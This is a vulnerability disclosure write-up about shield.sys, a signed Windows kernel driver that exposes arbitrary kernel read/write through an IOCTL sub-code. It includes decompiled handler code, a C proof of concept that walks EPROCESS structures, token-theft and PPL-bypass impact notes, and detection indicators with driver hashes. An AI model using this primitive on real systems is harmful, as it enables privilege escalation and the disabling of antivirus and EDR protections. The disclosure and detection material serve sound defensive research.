## Intro

Ever since learning about how game cheats leverage vulnerable drivers to load their own, I knew I wanted to find my own driver exploit. The problem is that BYOVD or Bring Your Own Vulnerable Driver is a well known attack vector, and so almost all well known software with historically unsafe drivers have been documented and patched. There are plenty of drivers, but sourcing viable candidates is the main blocker when approaching this project. 

Recently however, through a combination of custom tooling, static analysis, and months of work, I discovered `shield.sys`. It is a kernel driver with three versions from Horizon DataSys's Reboot Restore Rx *,* a disk restoration product that exposes kernel read/write on Win11 25H2 machines.

## Discovery

To avoid blindly analyzing tons of random utility software, I wrote a Python script to rank drivers based on specific criteria.

A suitable BYOVD driver must be:

1. Expose useful primitives — So the driver can do something, often relating to physical memory
2. Not blocked — Not on Microsoft's Vulnerable Driver blocklist, and less likely to be known by antivirus/anticheat
3. Signed — valid Authenticode signature so it loads on Windows
4. No required hardware — Many vulnerable drivers are not usable without specific PCI hardware

Because shield.sys does not have the classically exploitable imports (`MmMapIoSpace`, `ZwMapViewOfSection`, etc.), it scored poorly in terms of dangerous imports. However, the script marked it for manual review as a Standalone driver with `DEFAULT-DACL`, which were conditions I added to avoid earlier false positives. 

Many of the drivers I found required specific hardware to be enumerated by the Plug and Play (PnP) manager before creating their device. Without that hardware, the driver is neither usable nor exploitable. Standalone drivers create their device unconditionally on `DriverEntry`.

DEFAULT-DACL refers to the driver not passing an explicit security descriptor on device creation, meaning Administrators and SYSTEM can open it. While not as permissive as "World-accessible" (everyone can run it), threat actors with admin access can still use this to access the kernel.

The combination of these qualities was enough to warrant looking at the IOCTL handler.

## Vulnerability Analysis

### Device Creation

```c
RtlInitUnicodeString(&DestinationString, L"\\Device\\EAZShield");
RtlInitUnicodeString(&SymbolicLinkName, L"\\DosDevices\\EAZShield");

IoCreateDevice(
    DriverObject,
    0x98u,              // device extension size
    &DestinationString, // \\Device\\EAZShield
    0x9610u,            // DeviceType
    0,                  // no DeviceCharacteristics
    0,                  // not exclusive
    &qword_31570        // output device object
);

IoCreateSymbolicLink(&SymbolicLinkName, &DestinationString);
```

`IoCreateDevice` is called without a security descriptor, so DEFAULT-DACL is applied, and any admin can open `\\.\EAZShield`. The device is created unconditionally in DriverEntry with no hardware check, so the driver is standalone and usable for BYOVD.

### IOCTL Handler

```c
// sub-code is decoded from input buffer
v5 = Src[2];                          // full sub-code from input[+0x08]
v6 = *((unsigned __int16 *)Src + 5);  // high word: 0x0F routes to case 15

// ...other sub-codes omitted...

if ( v6 == 15 ) {
    switch ( (_DWORD)v5 ) {
        case 0xF0016:                             // <-- vulnerable path
            if ( !MmIsAddressValid(*((PVOID *)Src + 9)) )
                goto LABEL_198;                   // only validation
            v30 = Src[17];                        // length from input[+0x44]
            if ( *((_BYTE *)Src + 64) ) {         // direction from input[+0x40]
                v31 = *((char **)Src + 9);        // READ: src = kernel_va
                v32 = (char *)(Src + 20);         // dst = output buffer[+0x50]
            } else {
                v32 = *((char **)Src + 9);        // WRITE: dst = kernel_va
                v31 = (char *)(Src + 20);         // src = input buffer[+0x50]
            }
            memmove(v32, v31, v30);               // inlined — not in IAT
            break;
    }
}
```

The majority of sub-codes in this handler exist to serve the driver's legitimate purpose of reading and writing disk sectors, and communicating between kernel and user mode. `0xF0016` is notable because it operates on a caller's kernel virtual address with no restrictions. The only check is `MmIsAddressValid`, which Microsoft documents as not suitable for security checks. There is no bounds check, and no `ProbeForRead` / `ProbeForWrite`. 

Notably, the memory access here is inline `memmove`. This is why my script failed to flag the driver as likely exploitable, which has since helped me make its detection more robust.

## Proof of Concept

To prove the exploit viable, I wrote a quick PoC iterating EPROCESS structs, one of the first kernel techniques I learned.

```c
// kread: sends IOCTL 0x96102014 with sub-code 0xF0016 to \\.\EAZShield
BOOL kread(ULONG64 va, void *buf, DWORD len) {
    DWORD sz = 0x50 + len;
    BYTE *req = calloc(sz, 1);
    BYTE *out = calloc(sz, 1);

    *(DWORD   *)(req+0x00) = sz;           // IoStatus.Information — must cover output at +0x50
    *(DWORD   *)(req+0x04) = 0x444D4377;   // magic 'wCMD'
    *(DWORD   *)(req+0x08) = 0x000f0016;   // sub-code → memcpy path
    *(BYTE    *)(req+0x40) = 1;            // direction: READ
    *(DWORD   *)(req+0x44) = len;          // bytes to read
    *(ULONG64 *)(req+0x48) = va;           // target kernel VA

    DeviceIoControl(hDev, 0x96102014, req, sz, out, sz, &returned, NULL);
    memcpy(buf, out + 0x50, len);          // kernel data lands at +0x50
}
```

`kread` is a wrapper that builds the input buffer and calls `DeviceIoControl` against \\.\EAZShield. The input header occupies the first `0x50` bytes, so the driver writes its output immediately after at offset +0x50. The output buffer passed to DeviceIoControl must be large enough to cover both, otherwise Windows truncates the copy before the data is reached.

```c
// Get ntoskrnl base and resolve PsInitialSystemProcess
EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
ULONG64 ntbase = (ULONG64)drivers[0];

HMODULE ntmod = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
ULONG64 ps_offset = (ULONG64)GetProcAddress(ntmod, "PsInitialSystemProcess") - (ULONG64)ntmod;

// Read PsInitialSystemProcess -> System EPROCESS
ULONG64 system_eproc = kread64(ntbase + ps_offset);

// Walk ActiveProcessLinks
ULONG64 flink = kread64(system_eproc + EP_LINKS);
ULONG64 cur   = flink;
do {
    ULONG64 eproc = cur - EP_LINKS;
    ULONG64 pid   = kread64(eproc + EP_UNIQUEPID);
    char    name[16] = {0};
    kread(eproc + EP_IMAGENAME, name, 15);
    printf("0x%016llX  %-6llu  %s\n", eproc, pid, name);
    cur = kread64(cur);
} while (cur != flink);
```

Running as Administrator, the PoC reads `PsInitialSystemProcess` from kernel memory and walks along the `ActiveProcessLinks` list, returning the `EPROCESS` address of every running process, including critical processes like `MsMpEng.exe` (Windows Defender) and `lsass.exe`. These addresses are targetable for token theft, PPL bypass, and disabling EDR software. 

The following output was captured on a stock Windows 11 25H2 (build 26200) machine, filtered to show notable processes:

![EPROCESS walk output](/writeups/byovd-shield-eproc.png)

## Impact

An attacker with Administrator access can load shield.sys and operate with kernel access to bypass AV and EDR solutions. It exposes both a read and write, enabling: 

- Token theft: Read the SYSTEM process token from its EPROCESS and write it into the attacker's process, escalating from Administrator to SYSTEM
- PPL bypass: Zero out the `_PS_PROTECTION` field (EPROCESS+0x5fa) on a protected process like MsMpEng.exe or an EDR before touching it from usermode.

As of 2026-05-30, shield.sys is not on Microsoft's Vulnerable Driver Blocklist and loads successfully on a fully patched stock Windows 11 25H2 system with Secure Boot enabled.

## Detection

Because the read/write is an inlined memmove, there is no kernel ETW event for the memory access. Detection needs to happen at load time.

Indicators of Compromise:

- Windows Event 7045 — service creation: service name EAZShield, type kernel driver
- Sysmon Event ID 6 — driver load: match on shield.sys, shield-async.sys, or shieldwp.sys by filename
- SHA256 block: add the hashes below to your driver blocklist or EDR policy before Microsoft does

| Driver | SHA256 |
| --- | --- |
| shield.sys | b11db76aeab05f29e8f5d51cdfe70898a46fbd50a1245ca1aed39de10aafd401 |
| shield-async.sys | da3315363989b564a1b8b690bddfeb3bd81c1690a3da5813ca0c46a715fe94b0 |
| shieldwp.sys | b1547490f3040b1e3668ee195adbf2d312024809915d01a71ed75fae72971a9d |

Any process opening \\.\EAZShield that is not a Horizon DataSys or EAZ Solution product should be treated as suspicious. 

## Conclusion

Finding shield.sys taught me a great deal, both in terms of analyzing a novel exploit, and developing tools to accelerate the process and remove as much manual hunting as possible. It highlighted the nuance in driver exploitation beyond the overtly vulnerable primitives that I started the search looking for, having found this in a driver that appeared ordinary. Beyond that though, it was greatly fulfilling to get something working after learning about this methodology when I was 17 and first learning about the kernel. I feel more motivated to keep hunting for exploits than ever, and intend to document whatever I find.
